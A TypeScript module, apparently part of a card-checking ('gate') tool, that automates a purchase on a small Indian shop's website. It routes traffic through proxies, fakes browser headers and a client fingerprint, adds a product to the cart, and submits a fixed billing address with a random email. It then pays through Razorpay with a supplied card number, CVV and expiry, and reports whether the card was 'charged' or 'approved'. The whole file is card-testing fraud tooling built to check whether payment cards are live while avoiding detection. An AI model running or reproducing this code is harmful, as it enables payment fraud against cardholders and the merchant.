import { randomBytes } from "node:crypto";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import { randomEmail } from "@/gates/razorpay/fingerprint";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const baseUrl = "https://sudhafashionvizag.com";
const productSlug =
  "/petal-cut-white-flowers-classical-dance-hair-flowers-12-inch-kuchipudi-bharatanatyam";
const productUrl = `${baseUrl}${productSlug}`;
const productId = "426";
const fallbackAmount = 18000;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function xsrfToken(jar: CookieJar): string {
  const raw = jar.get("XSRF-TOKEN");
  return raw ? decodeURIComponent(raw) : "";
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function ajaxHeaders(jar: CookieJar, extra: Record<string, string> = {}): Record<string, string> {
  return browserHeaders({
    accept: "application/json, text/plain, */*",
    "x-requested-with": "XMLHttpRequest",
    "x-xsrf-token": xsrfToken(jar),
    origin: baseUrl,
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    cookie: cookieHeader(jar),
    ...extra,
  });
}

function multipartBody(fields: readonly (readonly [string, string])[]): {
  boundary: string;
  body: string;
} {
  const boundary = `----WebKitFormBoundary${randomBytes(8).toString("hex")}`;
  const parts = fields
    .map(
      ([name, value]) =>
        `--${boundary}\r\nContent-Disposition: form-data; name="${name}"\r\n\r\n${value}\r\n`,
    )
    .join("");
  return { boundary, body: `${parts}--${boundary}--\r\n` };
}

function extractPaymentVars(html: string): Record<string, unknown> | undefined {
  const match = html.match(/var\s+payment\s*=\s*(\{[\s\S]*?\});/);
  if (!match?.[1]) return undefined;
  try {
    return JSON.parse(match[1]) as Record<string, unknown>;
  } catch {
    return undefined;
  }
}

export const gate: GateModule = {
  command: "sfz",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      return nativeFetch(input, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string });
    };

    try {
      const productResponse = await proxiedFetch(productUrl, {
        headers: browserHeaders({ accept: "text/html,application/xhtml+xml,*/*;q=0.8" }),
        redirect: "follow",
      });
      mergeCookies(jar, productResponse.headers);
      await productResponse.text();
      if (productResponse.status >= 400) {
        return responses.error("Product page unavailable");
      }

      const cartForm = multipartBody([
        ["product_id", productId],
        ["is_buy_now", "1"],
        ["quantity", "1"],
      ]);
      const cartResponse = await proxiedFetch(`${baseUrl}/api/checkout/cart`, {
        method: "POST",
        headers: ajaxHeaders(jar, {
          "content-type": `multipart/form-data; boundary=${cartForm.boundary}`,
        }),
        body: cartForm.body,
      });
      mergeCookies(jar, cartResponse.headers);
      await cartResponse.text();
      if (cartResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const onepageResponse = await proxiedFetch(`${baseUrl}/checkout/onepage`, {
        headers: browserHeaders({
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          referer: productUrl,
          "upgrade-insecure-requests": "1",
          cookie: cookieHeader(jar),
        }),
        redirect: "follow",
      });
      mergeCookies(jar, onepageResponse.headers);
      await onepageResponse.text();
      if (onepageResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const addressBody = JSON.stringify({
        billing: {
          id: 0,
          first_name: "dee",
          last_name: "S",
          email: randomEmail(),
          address: ["99, Promenade Road, Near Thoms Bakry, Frazer Town", null],
          country: "IN",
          city: "Bangalore",
          postcode: "560033",
          phone: "8025800168",
          use_for_shipping: true,
          state: "KA",
        },
      });
      const addressResponse = await proxiedFetch(`${baseUrl}/api/checkout/onepage/addresses`, {
        method: "POST",
        headers: ajaxHeaders(jar, {
          "content-type": "application/json",
          referer: `${baseUrl}/checkout/onepage`,
        }),
        body: addressBody,
      });
      mergeCookies(jar, addressResponse.headers);
      await addressResponse.text();
      if (addressResponse.status >= 400) {
        return responses.error("Address step failed");
      }

      const paymentMethodBody = JSON.stringify({
        payment: {
          method: "razorpay",
          method_title: "Razorpay",
          description: "Razorpay",
          sort: "2",
          image: `${baseUrl}/themes/shop/default/build/assets/razorpay-Cbr80qFP.png`,
        },
      });
      const methodResponse = await proxiedFetch(
        `${baseUrl}/api/checkout/onepage/payment-methods`,
        {
          method: "POST",
          headers: ajaxHeaders(jar, {
            "content-type": "application/json",
            referer: `${baseUrl}/checkout/onepage`,
          }),
          body: paymentMethodBody,
        },
      );
      mergeCookies(jar, methodResponse.headers);
      await methodResponse.text();
      if (methodResponse.status >= 400) {
        return responses.error("Payment method step failed");
      }

      const orderResponse = await proxiedFetch(`${baseUrl}/api/checkout/onepage/orders`, {
        method: "POST",
        headers: ajaxHeaders(jar, {
          "content-type": "application/json",
          referer: `${baseUrl}/checkout/onepage`,
          "content-length": "0",
        }),
        body: "",
      });
      mergeCookies(jar, orderResponse.headers);
      const orderText = await orderResponse.text();
      let orderPayload: Record<string, unknown> = {};
      try {
        orderPayload = JSON.parse(orderText) as Record<string, unknown>;
      } catch {
        return responses.error("Invalid order response");
      }
      const orderData =
        orderPayload.data && typeof orderPayload.data === "object"
          ? (orderPayload.data as Record<string, unknown>)
          : {};
      const redirectUrl =
        typeof orderData.redirect_url === "string"
          ? orderData.redirect_url
          : `${baseUrl}/razorpay/payment/redirect`;

      const payPageResponse = await proxiedFetch(redirectUrl, {
        headers: browserHeaders({
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          referer: `${baseUrl}/checkout/onepage`,
          "upgrade-insecure-requests": "1",
          cookie: cookieHeader(jar),
        }),
        redirect: "follow",
      });
      mergeCookies(jar, payPageResponse.headers);
      const payPageHtml = await payPageResponse.text();
      if (payPageResponse.status >= 400) {
        return responses.error("Payment page unavailable");
      }

      const payment = extractPaymentVars(payPageHtml);
      if (!payment) {
        return responses.error("Razorpay checkout data not found");
      }
      const razorpayOrderId = typeof payment.order_id === "string" ? payment.order_id : "";
      const razorpayKey = typeof payment.key === "string" ? payment.key : "";
      const currency = typeof payment.currency === "string" ? payment.currency : "INR";
      const amountMinor =
        typeof payment.amount === "number" && payment.amount > 0
          ? payment.amount
          : fallbackAmount;
      if (!razorpayOrderId || !razorpayKey) {
        return responses.error("Razorpay order details not found");
      }

      const order: RazorpayOrder = { id: razorpayOrderId, amount: amountMinor, currency };
      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        razorpayKey,
        iin,
      );
      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId: razorpayKey,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const outcome = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (outcome.kind === "success") {
        return responses.charged("Charged ₹180");
      }
      if (outcome.kind === "auth") {
        const auth = await client.completeAuth(outcome.authUrl, outcome.paymentId);
        if (auth.kind === "success") {
          return responses.charged("Charged ₹180");
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({
        error: { description: outcome.description, reason: outcome.reason },
      });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};